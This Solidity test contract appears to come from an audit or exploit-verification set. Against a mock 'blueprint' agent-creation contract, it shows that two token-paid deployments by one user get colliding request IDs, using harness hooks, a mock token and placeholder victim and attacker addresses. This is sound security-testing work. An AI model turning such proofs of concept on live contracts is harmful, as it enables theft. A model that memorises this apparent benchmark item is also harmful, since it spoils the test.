// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L14b1_r2 is ExhibitHarness {
    address private victim = address(0xB0B);
    address private attacker = address(0xA77);
    uint256 private constant COST = 100 ether;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, COST * 2);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _create(address user, bytes32 pid, string memory serverURL) private returns (bool ok, bytes32 reqId) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "base64Proposal",
            address(0),
            serverURL,
            address(mockToken)
        );
        vm.prank(user);
        (ok, ) = address(blueprint).call(data);
        if (ok) {
            reqId = blueprint.getLatestDeploymentRequestID(user);
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid1 = keccak256("proj1");
        (bool ok1, bytes32 id1) = _create(victim, pid1, "url1");
        assertTrue(ok1, "first create failed");

        // Same projectId is blocked by newProject; use a fresh projectId as closest variant.
        bytes32 pid2 = keccak256("proj2");
        (bool ok2, bytes32 id2) = _create(victim, pid2, "url2");
        assertTrue(ok2, "second create failed");

        // Claim: requestIDs collide because index is hardcoded to 0.
        assertEq(id1, id2, "requestIDs do not collide");
    }
}
